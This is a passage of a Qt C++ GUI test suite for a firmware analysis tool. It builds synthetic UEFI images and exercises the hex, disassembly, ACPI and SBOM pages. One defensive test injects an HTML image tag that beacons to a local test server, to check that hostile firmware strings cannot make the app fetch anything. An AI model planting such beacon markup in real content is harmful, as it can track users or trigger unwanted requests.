#include <QtTest>
#include <QApplication>
#include <QDir>
#include <QDirIterator>
#include <QFile>
#include <QFileInfo>
#include <QQmlApplicationEngine>
#include <QQmlContext>
#include <QQuickWindow>
#include <QCryptographicHash>
#include <QUuid>
#include <unistd.h>
#include <QJsonDocument>
#include <QJsonObject>
#include <QJsonArray>
#include <QRegularExpression>
#include <QElapsedTimer>
#include <QJsonDocument>
#include <QSet>
#include <QQmlComponent>
#include <QQuickItem>
#include <QTcpServer>
#include <QTcpSocket>

#include "app/AppController.h"
#include "app/SourceEditor.h"
#include "app/HexView.h"
#include "app/Models.h"
#include "app/OfflineNetwork.h"
#include "app/VisualItems.h"
#include "core/Version.h"
#include "fixtures/Fixtures.h"
#include "core/Guid.h"
#include "core/Hash.h"
#include "lab/LabEvidence.h"
#include "lab/LabCommon.h"
#include "lab/LabCampaign.h"
#include "lab/LabVirtualMachine.h"
#include "research/CorpusIndex.h"

#include <cstdio>
#include <filesystem>

using namespace fs;

static QStringList gQmlWarnings;

static void qmlMessageHandler(QtMsgType type, const QMessageLogContext &ctx, const QString &msg)
{
    Q_UNUSED(ctx);
    if (msg.contains(QStringLiteral("qrc:/qml")) || msg.contains(QStringLiteral("TypeError")) || msg.contains(QStringLiteral("ReferenceError")) || msg.contains(QStringLiteral("Unable to assign")) || msg.contains(QStringLiteral("Cannot assign")) || msg.contains(QStringLiteral("is not a type"))) {
        gQmlWarnings.append(QStringLiteral("[%1] %2").arg(int(type)).arg(msg));
    }
}

namespace {

QString guiProcStartTicks(qint64 pid)
{
    QFile f(QStringLiteral("/proc/%1/stat").arg(pid));
    if (!f.open(QIODevice::ReadOnly))
        return {};
    const QByteArray text = f.readAll();
    const qsizetype rp = text.lastIndexOf(')');
    if (rp < 0)
        return {};
    const QList<QByteArray> fields = text.mid(rp + 1).trimmed().split(' ');
    // fields[0] is field 3 (state); starttime is field 22 -> index 19.
    return fields.size() > 19 ? QString::fromLatin1(fields.at(19)) : QString();
}

QString guiBootId()
{
    QFile f(QStringLiteral("/proc/sys/kernel/random/boot_id"));
    return f.open(QIODevice::ReadOnly) ? QString::fromLatin1(f.readAll()).trimmed() : QString();
}

/// Owned disk-backed scratch workspace for GUI tests with marker, stale recovery using
/// PID + /proc start ticks + boot ID (never PID existence alone), explicit retention and
/// cleanup failure reporting. Never deletes unmarked or concurrent active directories.
class GuiScratch {
public:
    explicit GuiScratch(const QString &campaign, bool keepOverride = false)
        : campaign_(campaign), keep_(keepOverride)
    {
        const QString envKeep = qEnvironmentVariable("FIRMWARESCOPE_KEEP_TEMP").trimmed().toLower();
        if (envKeep == QStringLiteral("1") || envKeep == QStringLiteral("true") || envKeep == QStringLiteral("yes") || envKeep == QStringLiteral("on"))
            keep_ = true;
        QString base = qEnvironmentVariable("FIRMWARESCOPE_SCRATCH_DIR").trimmed();
        if (base.isEmpty()) {
            const QString src = QStringLiteral(FIRMWARESCOPE_SOURCE_DIR);
            base = QDir(src).absoluteFilePath(QStringLiteral(".artifacts/scratch"));
        }
        base_ = QDir(base).absolutePath();
        QDir().mkpath(base_);
        recoverStale();
        const QString token = QUuid::createUuid().toString(QUuid::Id128);
        token_ = token;
        root_ = base_ + QLatin1Char('/') + campaign_ + QStringLiteral("-") + QString::number(QCoreApplication::applicationPid()) +
                QStringLiteral("-") + token.left(8);
        valid_ = QDir().mkpath(root_) && QFileInfo(root_).isDir() && !QFileInfo(root_).isSymLink();
        if (!valid_) {
            std::fprintf(stderr, "CLEANUP FAILURE: cannot create owned GUI scratch directory '%s'\n", root_.toUtf8().constData());
            return;
        }
        marker_ = QJsonObject{{QStringLiteral("schema"), QStringLiteral("firmwarescope.scratch-owner.v1")},
                              {QStringLiteral("campaign"), campaign_},
                              {QStringLiteral("ownerPid"), static_cast<double>(QCoreApplication::applicationPid())},
                              {QStringLiteral("ownerToken"), token_},
                              {QStringLiteral("ownerStartTicks"), guiProcStartTicks(QCoreApplication::applicationPid())},
                              {QStringLiteral("bootId"), guiBootId()},
                              {QStringLiteral("retain"), keep_},
                              {QStringLiteral("path"), QFileInfo(root_).absoluteFilePath()},
                              {QStringLiteral("createdAt"), QDateTime::currentDateTimeUtc().toString(Qt::ISODateWithMs)}};
        QFile mf(markerPath());
        if (!mf.open(QIODevice::WriteOnly | QIODevice::Truncate) || mf.write(QJsonDocument(marker_).toJson(QJsonDocument::Indented)) < 0) {
            valid_ = false;
            valid_ = false;
            std::fprintf(stderr, "CLEANUP FAILURE: cannot write GUI scratch ownership marker '%s'\n", markerPath().toUtf8().constData());
        }
    }
    ~GuiScratch()
    {
        if (!valid_)
            return;
        if (!cleanup())
            std::fprintf(stderr, "CLEANUP FAILURE: GUI scratch workspace retained after failed cleanup: %s\n", root_.toUtf8().constData());
    }
    GuiScratch(const GuiScratch &) = delete;
    GuiScratch &operator=(const GuiScratch &) = delete;

    bool isValid() const { return valid_; }
    QString path() const { return root_; }
    QString filePath(const QString &rel) const { return QDir(root_).filePath(rel); }
    QString markerPath() const { return root_ + QStringLiteral("/.firmwarescope-scratch-owner.json"); }

    bool cleanup()
    {
        if (!valid_ || cleaned_)
            return true;
        if (keep_) {
            if (!reportedKeep_) {
                std::fprintf(stderr, "SCRATCH RETAINED (debug): %s\n", root_.toUtf8().constData());
                reportedKeep_ = true;
            }
            return true;
        }
        QFile mf(markerPath());
        if (QFileInfo(root_).isSymLink() || !QFileInfo(root_).isDir() || !mf.open(QIODevice::ReadOnly)) {
            std::fprintf(stderr, "CLEANUP FAILURE: refusing unsafe GUI scratch cleanup: %s\n", root_.toUtf8().constData());
            return false;
        }
        const QJsonObject m = QJsonDocument::fromJson(mf.readAll()).object();
        mf.close();
        if (m.value(QStringLiteral("schema")).toString() != QStringLiteral("firmwarescope.scratch-owner.v1") ||
            m.value(QStringLiteral("ownerToken")).toString() != token_ ||
            m.value(QStringLiteral("path")).toString() != QFileInfo(root_).absoluteFilePath()) {
            std::fprintf(stderr, "CLEANUP FAILURE: GUI scratch ownership marker mismatch: %s\n", root_.toUtf8().constData());
            return false;
        }
        if (!QDir(root_).removeRecursively() || QFileInfo::exists(root_)) {
            std::fprintf(stderr, "CLEANUP FAILURE: could not remove owned GUI scratch directory: %s\n", root_.toUtf8().constData());
            return false;
        }
        cleaned_ = true;
        return true;
    }

private:
    static bool markerActive(const QJsonObject &m)
    {
        const QString boot = m.value(QStringLiteral("bootId")).toString();
        const QString currentBoot = guiBootId();
        if (!boot.isEmpty() && !currentBoot.isEmpty() && boot != currentBoot)
            return false;
        if (boot.isEmpty() || currentBoot.isEmpty())
            return true; // conservative unknown: never assume stale
        const double pidValue = m.value(QStringLiteral("ownerPid")).toDouble(-1);
        if (pidValue <= 0)
            return true;
        const QString live = guiProcStartTicks(static_cast<qint64>(pidValue));
        if (live.isEmpty())
            return false;
        return live == m.value(QStringLiteral("ownerStartTicks")).toString();
    }
    void recoverStale()
    {
        QDir base(base_);
        const QFileInfoList entries = base.entryInfoList(QDir::Dirs | QDir::NoDotAndDotDot | QDir::Hidden | QDir::NoSymLinks);
        for (const QFileInfo &fi : entries) {
            if (fi.isSymLink() || !fi.isDir())
                continue;
            const QString mpath = fi.absoluteFilePath() + QStringLiteral("/.firmwarescope-scratch-owner.json");
            QFile mf(mpath);
            if (!mf.open(QIODevice::ReadOnly))
                continue; // unowned, never delete
            const QJsonObject m = QJsonDocument::fromJson(mf.readAll()).object();
            mf.close();
            const QString camp = m.value(QStringLiteral("campaign")).toString();
            if (!camp.startsWith(QStringLiteral("gui-")))
                continue; // not our GUI test campaign (e.g. Python acceptance scratch)
            if (m.value(QStringLiteral("schema")).toString() != QStringLiteral("firmwarescope.scratch-owner.v1") ||
                m.value(QStringLiteral("path")).toString() != fi.absoluteFilePath() ||
                !fi.fileName().startsWith(camp + QStringLiteral("-")))
                continue; // invalid/unrelated, never delete
            if (m.value(QStringLiteral("retain")).toBool(false))
                continue;
            if (markerActive(m))
                continue; // concurrent active GUI test run
            if (!QDir(fi.absoluteFilePath()).removeRecursively() || QFileInfo::exists(fi.absoluteFilePath()))
                std::fprintf(stderr, "CLEANUP FAILURE: cannot recover stale GUI scratch %s\n", fi.absoluteFilePath().toUtf8().constData());
        }
    }

    QString campaign_;
    QString base_;
    QString token_;
    QString root_;
    QJsonObject marker_;
    bool valid_ = false;
    bool keep_ = false;
    bool cleaned_ = false;
    bool reportedKeep_ = false;
};

using namespace fs::test;

QByteArray buildImage(const QByteArray &rawPayload)
{
    using namespace fs::test;
    const char *guidA = "A1000000-1111-2222-3333-444444444444";
    const char *guidB = "B2000000-1111-2222-3333-444444444444";
    const char *guidC = "C3000000-1111-2222-3333-444444444444";
    QByteArray depex;
    depex.append('\x02');
    depex.append(guidBytes(guidB));
    depex.append('\x08');
    const QByteArray file1 = makeFfsFile(guidA, 0x07, 0x00,
                                         makeUiSection("GUI Driver") + makeSection(0x19, rawPayload) + makeSection(0x19, QByteArray("SecureBoot marker OpenSSL 1.1.1w")) + makeSection(0x10, makePe64()) + makeSection(0x13, depex));
    const QByteArray nested = makeSection(0x19, QByteArray("DECODED PAYLOAD"));
    const QByteArray file2 = makeFfsFile(guidB, 0x02, 0x00, makeLzmaGuidSection(nested));
    QByteArray aml;
    const unsigned char amlBytes[] = {0x10, 0x1A, 0x5F, 'S', 'B', '_', 0x14, 0x09, '_', 'S', 'T', 'A', 0x00, 0x00,
                                      0x5B, 0x82, 0x05, 'D', 'E', 'V', '0', 0x00};
    aml.append(reinterpret_cast<const char *>(amlBytes), sizeof(amlBytes));
    const QByteArray dsdt = makeAcpiTable("DSDT", 2, aml, true, "FSTEST", "DSDT0001");
    const QByteArray file3 = makeFfsFile(guidC, 0x01, 0x00, makeMadt() + dsdt);
    return makeFirmwareVolume({file1, file2, file3}, "8C8CE578-8A3D-4F1C-9935-896185C32DD3", true, 0x1000, nullptr, 0x180);
}

QByteArray guiCertSignatureList(const QByteArray &certDer)
{
    const auto typeGuid = Guid::parse("a5c059a1-94e4-4aa7-87b5-ab155c2bf072");
    if (!typeGuid)
        return {};
    const auto bytes = typeGuid->bytes();
    QByteArray out(reinterpret_cast<const char *>(bytes.data()), 16);
    auto put32 = [&](quint32 v) {
        for (int i = 0; i < 4; ++i)
            out.append(static_cast<char>((v >> (8 * i)) & 0xFF));
    };
    const quint32 sigSize = 16 + static_cast<quint32>(certDer.size());
    const quint32 listSize = 28 + sigSize;
    put32(listSize);
    put32(0);
    put32(sigSize);
    out += QByteArray(16, '\0');
    out += certDer;
    return out;
}

QByteArray guiCryptoFirmware()
{
    QFile cert(QStringLiteral(FIRMWARESCOPE_TEST_FIXTURE_DIR) + QStringLiteral("/crypto/root.der"));
    if (!cert.open(QIODevice::ReadOnly))
        return {};
    const QByteArray der = cert.readAll();
    cert.close();
    const QByteArray payload = QByteArrayLiteral("prefix ") + guiCertSignatureList(der) + QByteArrayLiteral(" suffix");
    const QByteArray file = makeFfsFile("A9000000-1111-2222-3333-444444444444", 0x01, 0x00, payload);
    return makeFirmwareVolume({file});
}

QByteArray guiDependencyFirmware()
{
    auto makeDep = [](const char *guid) {
        const auto g = Guid::parse(guid);
        QByteArray out;
        out.append('\x02');
        if (g) {
            const auto b = g->bytes();
            out.append(reinterpret_cast<const char *>(b.data()), 16);
        }
        out.append('\x08');
        return out;
    };
    const QByteArray fileA = makeFfsFile("D1000000-1111-2222-3333-444444444444", 0x07, 0x00,
                                         makeUiSection("GUI Alpha Driver") + makeSection(0x13, makeDep("D2000000-1111-2222-3333-444444444444")));
    const QByteArray fileB = makeFfsFile("D2000000-1111-2222-3333-444444444444", 0x07, 0x00,
                                         makeUiSection("GUI Beta Driver") + makeSection(0x13, makeDep("D1000000-1111-2222-3333-444444444444")));
    return makeFirmwareVolume({fileA, fileB});
}

} // namespace

class GuiTests : public QObject {
    Q_OBJECT
private:
    std::unique_ptr<GuiScratch> temp_;
    std::unique_ptr<AppController> app_;
    OfflineNetworkAccessManagerFactory offlineNetwork_;
    std::unique_ptr<QQmlApplicationEngine> engine_;

    void reloadEngine()
    {
        const auto roots = engine_->rootObjects();
        for (QObject *r : roots)
            delete r;
        engine_->clearComponentCache();
        engine_->load(QUrl(QStringLiteral("qrc:/qml/Main.qml")));
        QCoreApplication::processEvents();
    }

    void checkQml(const char *where)
    {
        QTest::qWait(90);
        QCoreApplication::processEvents();
        QVERIFY2(gQmlWarnings.isEmpty(), qPrintable(QStringLiteral("QML warnings at %1:\n%2").arg(QString::fromLatin1(where), gQmlWarnings.join(QLatin1Char('\n')))));
        gQmlWarnings.clear();
    }

private slots:
    void initTestCase()
    {
        qInstallMessageHandler(qmlMessageHandler);
        QCoreApplication::setOrganizationName(QStringLiteral("FirmwareScopeTests"));
        QCoreApplication::setApplicationName(QStringLiteral("FirmwareScopeGuiTests"));
        QCoreApplication::setApplicationVersion(QString::fromLatin1(kAppVersion));
        temp_ = std::make_unique<GuiScratch>(QStringLiteral("gui-tests"));
        QVERIFY(temp_->isValid());

        qmlRegisterUncreatableType<AppController>("FirmwareScope", 1, 0, "AppController", QStringLiteral("C++"));
        qmlRegisterUncreatableType<ImageDocument>("FirmwareScope", 1, 0, "ImageDocument", QStringLiteral("C++"));
        qmlRegisterUncreatableType<FirmwareTreeModel>("FirmwareScope", 1, 0, "FirmwareTreeModel", QStringLiteral("C++"));
        qmlRegisterUncreatableType<RecordListModel>("FirmwareScope", 1, 0, "RecordListModel", QStringLiteral("C++"));
        qmlRegisterUncreatableType<SearchFilterProxy>("FirmwareScope", 1, 0, "SearchFilterProxy", QStringLiteral("C++"));
        qmlRegisterType<HexView>("FirmwareScope", 1, 0, "HexView");
        qmlRegisterType<EntropyChart>("FirmwareScope", 1, 0, "EntropyChart");
        qmlRegisterType<DependencyGraphView>("FirmwareScope", 1, 0, "DependencyGraphView");
        qmlRegisterType<RelationshipGraphView>("FirmwareScope", 1, 0, "RelationshipGraphView");
        qmlRegisterType<SourceCodeHighlighter>("FirmwareScope", 1, 0, "SourceCodeHighlighter");

        app_ = std::make_unique<AppController>();
        engine_ = std::make_unique<QQmlApplicationEngine>();
        engine_->setNetworkAccessManagerFactory(&offlineNetwork_);
        engine_->rootContext()->setContextProperty(QStringLiteral("app"), app_.get());
        QObject::connect(app_.get(), &AppController::languageChangeRequested, this, [this]() {
            QTimer::singleShot(0, this, [this]() { reloadEngine(); });
        });
        engine_->load(QUrl(QStringLiteral("qrc:/qml/Main.qml")));
        QVERIFY(!engine_->rootObjects().isEmpty());
        QVERIFY(engine_->rootObjects().first()->isWindowType());
        checkQml("initial load");
    }

    void qmlNavigatesEmptyPages()
    {
        const QStringList pages = {"overview", "explorer", "embedded", "layout", "hex", "compare", "executables", "disassembly", "acpi",
                                   "graph", "entropy", "strings", "security", "securityinventory", "intelligence", "components", "knowledge", "reports", "ghidra", "assistant", "settings", "binary", "development", "architecture", "matrix", "laboratory", "investigation"};
        for (const QString &p : pages) {
            gQmlWarnings.clear();
            app_->setCurrentPage(p);
            checkQml(qPrintable(QStringLiteral("empty page %1").arg(p)));
        }
    }

    void firmwareTextNeverTriggersNetworkAccess()
    {
        // Strings recovered from hostile images may contain markup. They must neither be rendered as
        // rich text nor make the offline application fetch remote resources.
        QTcpServer server;
        QVERIFY(server.listen(QHostAddress::LocalHost));
        int connections = 0;
        QObject::connect(&server, &QTcpServer::newConnection, this, [&]() {
            while (QTcpSocket *socket = server.nextPendingConnection()) {
                ++connections;
                socket->disconnectFromHost();
            }
        });
        const QString markup = QStringLiteral("<img src='http://127.0.0.1:%1/beacon'>").arg(server.serverPort());
        const auto show = [&](QQmlEngine &engine, const QByteArray &type) {
            QQmlComponent component(&engine);
            component.setData("import QtQuick\nimport \"qrc:/qml/components\"\n" + type, QUrl(QStringLiteral("qrc:/qml/NetworkProbe.qml")));
            std::unique_ptr<QObject> object(component.create());
            if (!object)
                return false;
            object->setProperty("text", markup);
            QTest::qWait(400);
            return true;
        };
        QQmlEngine unrestricted;
        QVERIFY(show(unrestricted, "Text {}"));
        QVERIFY2(connections > 0, "control: default Text formatting is expected to fetch image sources");
        connections = 0;
        QVERIFY(show(unrestricted, "PlainText {}"));
        QCOMPARE(connections, 0);
        QQmlEngine offline;
        offline.setNetworkAccessManagerFactory(&offlineNetwork_);
        QVERIFY(show(offline, "Text {}"));
        QVERIFY(show(offline, "Text { textFormat: Text.RichText }"));
        QCOMPARE(connections, 0);
        gQmlWarnings.clear();
    }

    void qmlUsesPlainTextForDynamicStrings()
    {
        // A bare Text item defaults to AutoText; only explicitly escaped rich text may use it.
        static const QRegularExpression bareText(QStringLiteral("(?<![\\w.])Text\\s*\\{([^{}]*)"));
        QDirIterator it(QStringLiteral(":/qml"), {QStringLiteral("*.qml")}, QDir::Files, QDirIterator::Subdirectories);
        int files = 0;
        while (it.hasNext()) {
            QFile file(it.next());
            QVERIFY(file.open(QIODevice::ReadOnly));
            ++files;
            const QString source = QString::fromUtf8(file.readAll());
            auto matches = bareText.globalMatch(source);
            while (matches.hasNext())
                QVERIFY2(matches.next().captured(1).contains(QStringLiteral("textFormat:")),
                         qPrintable(QStringLiteral("%1 uses Text without an explicit textFormat; use PlainText").arg(file.fileName())));
        }
        QVERIFY(files > 30);
    }

    void opensFirmwareAndShowsActualTree()
    {
        const QString path = temp_->filePath(QStringLiteral("gui-fixture.bin"));
        QVERIFY(test::writeFile(path, buildImage("HELLO GUI WORLD")));
        gQmlWarnings.clear();
        QVERIFY(app_->openImagePath(path));
        QTRY_VERIFY_WITH_TIMEOUT(app_->imageCount() == 1 && app_->activeDocument() != nullptr, 10000);
        ImageDocument *doc = app_->activeDocument();
        QVERIFY(doc != nullptr);
        QVERIFY(doc->image_ != nullptr);
        QVERIFY(doc->image_->stats.firmwareVolumeCount == 1);
        QVERIFY(doc->image_->stats.fileCount == 3);
        QVERIFY(doc->treeModel()->rowCount() > 0);
        QVERIFY(doc->stringsModel() != nullptr);
        QVERIFY(doc->sha256_.size() == 64);
        checkQml("open image overview");
        app_->setCurrentPage(QStringLiteral("explorer"));
        checkQml("explorer with tree");
    }

    void explorerHexAndDerivedStream()
    {
        ImageDocument *doc = app_->activeDocument();
        QVERIFY(doc);
        const int fileA = doc->treeModel()->nodeIdForGuid(QStringLiteral("A1000000-1111-2222-3333-444444444444"));
        QVERIFY(fileA >= 0);
        app_->setCurrentPage(QStringLiteral("explorer"));
        app_->selectTreeNode(fileA);
        checkQml("select original node");
        QCOMPARE(app_->inspector().value(QStringLiteral("kind")).toString(), QStringLiteral("node"));
        QVERIFY(!app_->inspector().value(QStringLiteral("fields")).toList().isEmpty());
        QVERIFY(!doc->hexDerived_);
        QVERIFY(doc->hexHighlightLength_ > 0);
        app_->setCurrentPage(QStringLiteral("hex"));
        checkQml("hex page original");
        HexView *hex = nullptr;
        for (QObject *root : engine_->rootObjects()) {
            hex = root->findChild<HexView *>();
            if (hex)
                break;
        }
        QVERIFY(hex != nullptr);
        QCOMPARE(hex->documentObject(), static_cast<QObject *>(doc));
        QCOMPARE(hex->bytesPerRow(), app_->bytesPerRow());
        app_->updateHexSelection(0, 16);
        QCoreApplication::processEvents();
        QVERIFY(!app_->hexInspection().value(QStringLiteral("fields")).toList().isEmpty());
        QVERIFY(app_->hexInspection().value(QStringLiteral("fields")).toList().size() >= 5);

        app_->searchHex(QStringLiteral("4D 5A ?? ??"), QStringLiteral("hex"));
        QTRY_VERIFY_WITH_TIMEOUT(app_->hexSearchHits().size() >= 1, 5000);
        app_->hexNextHit();
        app_->hexPrevHit();
        checkQml("hex search results");
        app_->searchHex(QStringLiteral("not-present-xyz"), QStringLiteral("text"));
        QTRY_VERIFY_WITH_TIMEOUT(app_->hexSearchHits().isEmpty(), 5000);
        checkQml("hex search empty");

        // Find the GUID-defined LZMA section and verify derived stream semantics in the UI.
        doc->treeModel()->expandAll(1000);
        int derivedNode = -1;
        for (int row = 0; row < doc->treeModel()->rowCount(); ++row) {
            const int id = doc->treeModel()->nodeIdForRow(row);
            FirmwareNode *n = doc->treeModel()->node(id);
            if (n && n->derived && n->provenance.contains(QStringLiteral("LZMA")) && n->type == NodeType::Section) {
                derivedNode = id;
                break;
            }
        }
        QVERIFY(derivedNode >= 0);
        app_->setCurrentPage(QStringLiteral("explorer"));
        doc->treeModel()->revealNode(derivedNode);
        app_->selectTreeNode(derivedNode);
        checkQml("select derived section");
        QVERIFY(doc->hexDerived_);
        QVERIFY(doc->hexProvenance_.contains(QStringLiteral("LZMA")));
        QVERIFY(doc->treeModel()->currentVisibleRow() >= 0);
        QCOMPARE(app_->inspector().value(QStringLiteral("kind")).toString(), QStringLiteral("node"));
        app_->setCurrentPage(QStringLiteral("hex"));
        checkQml("derived stream page");
        app_->askAssistant(QStringLiteral("hex"));
        checkQml("assistant prepared from hex");
        QVERIFY(app_->assistantContextInfo().value(QStringLiteral("evidenceCount")).toInt() >= 1);
        app_->setCurrentPage(QStringLiteral("settings"));
        checkQml("settings page after context");
    }

    void runsOnDemandAnalyses()
    {
        ImageDocument *doc = app_->activeDocument();
        QVERIFY(doc);
        app_->setCurrentPage(QStringLiteral("overview"));
        app_->runStrings();
        QTRY_VERIFY_WITH_TIMEOUT(doc->stringsState() == QStringLiteral("done"), 8000);
        QVERIFY(doc->stringsModel()->rowCount() > 0);
        app_->setCurrentPage(QStringLiteral("strings"));
        checkQml("strings with results");

        app_->runEntropy();
        QTRY_VERIFY_WITH_TIMEOUT(doc->entropyState() == QStringLiteral("done"), 8000);
        QVERIFY(doc->entropySummary().value(QStringLiteral("ok")).toBool());
        QVERIFY(doc->entropyPoints().size() > 0);
        app_->setCurrentPage(QStringLiteral("entropy"));
        checkQml("entropy chart");

        app_->runSignatures();
        QTRY_VERIFY_WITH_TIMEOUT(doc->signaturesState() == QStringLiteral("done"), 8000);
        QVERIFY(doc->signaturesModel()->rowCount() > 0);

        app_->runStatistics();
        QTRY_VERIFY_WITH_TIMEOUT(doc->statsState() == QStringLiteral("done"), 8000);
        QVERIFY(doc->statsModel()->rowCount() > 5);

        app_->setCurrentPage(QStringLiteral("security"));
        checkQml("security review");
        if (doc->findingsModel()->rowCount() > 0) {
            app_->selectFindingRow(0);
            checkQml("finding selected");
            QCOMPARE(app_->inspector().value(QStringLiteral("kind")).toString(), QStringLiteral("finding"));
        }
        if (doc->stringsModel()->rowCount() > 0) {
            app_->setCurrentPage(QStringLiteral("strings"));
            app_->selectStringRow(0);
            checkQml("string selected");
            QCOMPARE(app_->inspector().value(QStringLiteral("kind")).toString(), QStringLiteral("string"));
        }
    }

    void executablesDisassemblyAcpiGraph()
    {
        ImageDocument *doc = app_->activeDocument();
        QVERIFY(doc);
        QVERIFY(doc->execRecords_.size() >= 1);
        app_->setCurrentPage(QStringLiteral("executables"));
        app_->selectExecutableRow(0);
        checkQml("executable selected");
        QVERIFY(!doc->executableDetail().isEmpty());
        QCOMPARE(app_->inspector().value(QStringLiteral("kind")).toString(), QStringLiteral("executable"));

        app_->runDisassembly(QStringLiteral("x64"), QStringLiteral("0x0"), QStringLiteral("48"), QStringLiteral("0x1000"));
        QCoreApplication::processEvents();
        QCOMPARE(app_->disasmState(), QStringLiteral("done"));
        QVERIFY(app_->disasmModel()->rowCount() > 0);
        app_->setCurrentPage(QStringLiteral("disassembly"));
        checkQml("disassembly table");
        app_->selectDisasmRow(0);
        checkQml("instruction selected");
        QCOMPARE(app_->inspector().value(QStringLiteral("kind")).toString(), QStringLiteral("disassembly"));
        app_->showDisasmInstructionInHex();
        checkQml("instruction hex jump");
        QCOMPARE(app_->currentPage(), QStringLiteral("hex"));
        app_->setCurrentPage(QStringLiteral("executables"));
        app_->disassembleSelectedExecutable();
        checkQml("auto disassembly from executable");
        QCOMPARE(app_->currentPage(), QStringLiteral("disassembly"));

        QVERIFY(doc->acpi_.tables.size() >= 2);
        int dsdtRow = -1;
        for (int i = 0; i < static_cast<int>(doc->acpi_.tables.size()); ++i) {
            if (doc->acpi_.tables[static_cast<size_t>(i)].signature == QStringLiteral("DSDT"))
                dsdtRow = i;
        }
        QVERIFY(dsdtRow >= 0);
        app_->setCurrentPage(QStringLiteral("acpi"));
        app_->selectAcpiRow(dsdtRow);
        checkQml("acpi selected");
        QCOMPARE(app_->inspector().value(QStringLiteral("kind")).toString(), QStringLiteral("acpi"));
        QVERIFY(app_->inspector().value(QStringLiteral("fields")).toList().size() > 4);
        app_->analyzeAcpiAml(false);
        QTRY_VERIFY_WITH_TIMEOUT(doc->amlState() == QStringLiteral("done"), 10000);
        QCOMPARE(app_->amlInfo().value(QStringLiteral("backend")).toString(), QStringLiteral("internal-heuristic"));
        QVERIFY(app_->amlInfo().value(QStringLiteral("objectCount")).toInt() >= 1);
        QVERIFY(app_->amlObjectsModel()->rowCount() >= 1);
        app_->setAmlQuery(QStringLiteral("DEV0"));
        QVERIFY(app_->amlObjectsProxy()->rowCount() >= 1);
        app_->setAmlQuery(QStringLiteral("no-such-acpi-object"));
        QCOMPARE(app_->amlObjectsProxy()->rowCount(), 0);
        app_->setAmlQuery(QString());
        app_->selectAmlTable(dsdtRow);
        checkQml("acpi namespace and ASL tabs");
        QVERIFY(!app_->acpiAslText().isEmpty());
        app_->setCurrentPage(QStringLiteral("acpi"));
        checkQml("acpi page after AML");

        app_->setCurrentPage(QStringLiteral("securityinventory"));
        QTRY_VERIFY_WITH_TIMEOUT(doc->securityInventoryState_ == QStringLiteral("done"), 10000);
        checkQml("security inventory page");
        QCOMPARE(app_->securityInventoryInfo().value(QStringLiteral("state")).toString(), QStringLiteral("done"));
        QVERIFY(app_->securityInventoryModel()->rowCount() >= 1);
        app_->setSecurityInventoryFilter(QStringLiteral("SecureBoot"));
        QVERIFY(app_->securityInventoryProxy()->rowCount() >= 1);
        app_->setSecurityInventoryFilter(QString());
        QCOMPARE(app_->securityInventoryInfo().value(QStringLiteral("cryptographicallyVerifiedCount")).toInt(), 0);
        QCOMPARE(app_->securityInventoryInfo().value(QStringLiteral("trustEstablishedCount")).toInt(), 0);
        QCOMPARE(app_->securityInventoryInfo().value(QStringLiteral("runtimeConfigurationVerifiedCount")).toInt(), 0);

        app_->setCurrentPage(QStringLiteral("components"));
        QTRY_VERIFY_WITH_TIMEOUT(doc->componentInventoryState_ == QStringLiteral("done"), 10000);
        checkQml("components page");
        QCOMPARE(app_->componentInventoryInfo().value(QStringLiteral("state")).toString(), QStringLiteral("done"));
        QVERIFY(app_->componentInventoryModel()->rowCount() >= 1);
        app_->setComponentInventoryFilter(QStringLiteral("OpenSSL"));
        QVERIFY(app_->componentInventoryProxy()->rowCount() >= 1);
        app_->setComponentInventoryFilter(QString());
        const QString spdxPath = temp_->filePath(QStringLiteral("gui_sbom.spdx.json"));
        const QString cdxPath = temp_->filePath(QStringLiteral("gui_sbom.cdx.json"));
        app_->exportSbomToPath(QStringLiteral("spdx"), spdxPath);
        app_->exportSbomToPath(QStringLiteral("cyclonedx"), cdxPath);
        QVERIFY(QFileInfo::exists(spdxPath));
        QVERIFY(QFileInfo::exists(cdxPath));
        {
            QFile f(spdxPath);
            QVERIFY(f.open(QIODevice::ReadOnly));
            const QJsonObject root = QJsonDocument::fromJson(f.readAll()).object();
            QCOMPARE(root.value(QStringLiteral("spdxVersion")).toString(), QStringLiteral("SPDX-2.3"));
            QVERIFY(root.value(QStringLiteral("packages")).toArray().size() >= 2);
        }
        {
            QFile f(cdxPath);
            QVERIFY(f.open(QIODevice::ReadOnly));
            const QJsonObject root = QJsonDocument::fromJson(f.readAll()).object();
            QCOMPARE(root.value(QStringLiteral("bomFormat")).toString(), QStringLiteral("CycloneDX"));
            QVERIFY(root.value(QStringLiteral("components")).toArray().size() >= 1);
        }
        checkQml("components after SBOM export");
        app_->setCurrentPage(QStringLiteral("overview"));

        QVERIFY(doc->dependencyGraph().value(QStringLiteral("nodeCount")).toInt() >= 2);
        app_->setCurrentPage(QStringLiteral("graph"));
        app_->selectGraphNode(QStringLiteral("B2000000-1111-2222-3333-444444444444"));
        checkQml("graph with node selected");
        QCOMPARE(app_->inspector().value(QStringLiteral("kind")).toString(), QStringLiteral("graph"));
        app_->askAssistant(QStringLiteral("graph"));
        checkQml("assistant graph context");
        QVERIFY(app_->assistantContextInfo().value(QStringLiteral("error")).toString().isEmpty());

        app_->setCurrentPage(QStringLiteral("relationships"));
        checkQml("relationship graph page");
        QVERIFY(app_->relationshipGraph().value(QStringLiteral("nodeCount")).toInt() > 0);
        QVERIFY(app_->relationshipGraph().value(QStringLiteral("edges")).toList().size() > 0);
        app_->setRelationshipSearch(QStringLiteral("Firmware"));
        checkQml("relationship search");
        QVERIFY(app_->relationshipList().size() >= 1);
        app_->setRelationshipFilterKind(QStringLiteral("firmware-volume"));
        QVERIFY(app_->relationshipList().size() >= 1);
        app_->setRelationshipSearch(QString());
        app_->setRelationshipFilterKind(QStringLiteral("all"));
        app_->setRelationshipShowInferred(false);
        checkQml("relationship inferred hidden");
        app_->setRelationshipShowInferred(true);
        app_->resetRelationshipGraph();
        const QVariantList relNodes = app_->relationshipGraph().value(QStringLiteral("nodes")).toList();
        QVERIFY(!relNodes.isEmpty());
        const QString rootId = relNodes.front().toMap().value(QStringLiteral("id")).toString();
        app_->selectRelationshipNode(rootId);
        checkQml("relationship node selected");
        QVERIFY(!app_->relationshipSelection().isEmpty());
        app_->toggleRelationshipNode(rootId);
        checkQml("relationship node collapsed");
        app_->resetRelationshipGraph();
        app_->setCurrentPage(QStringLiteral("overview"));
    }

    void comparisonWorkspace()
    {
        const QString path2 = temp_->filePath(QStringLiteral("gui-fixture-v2.bin"));
        QVERIFY(test::writeFile(path2, buildImage("HELLO GUI WORLD CHANGED")));
        gQmlWarnings.clear();
        QVERIFY(app_->openImagePath(path2));
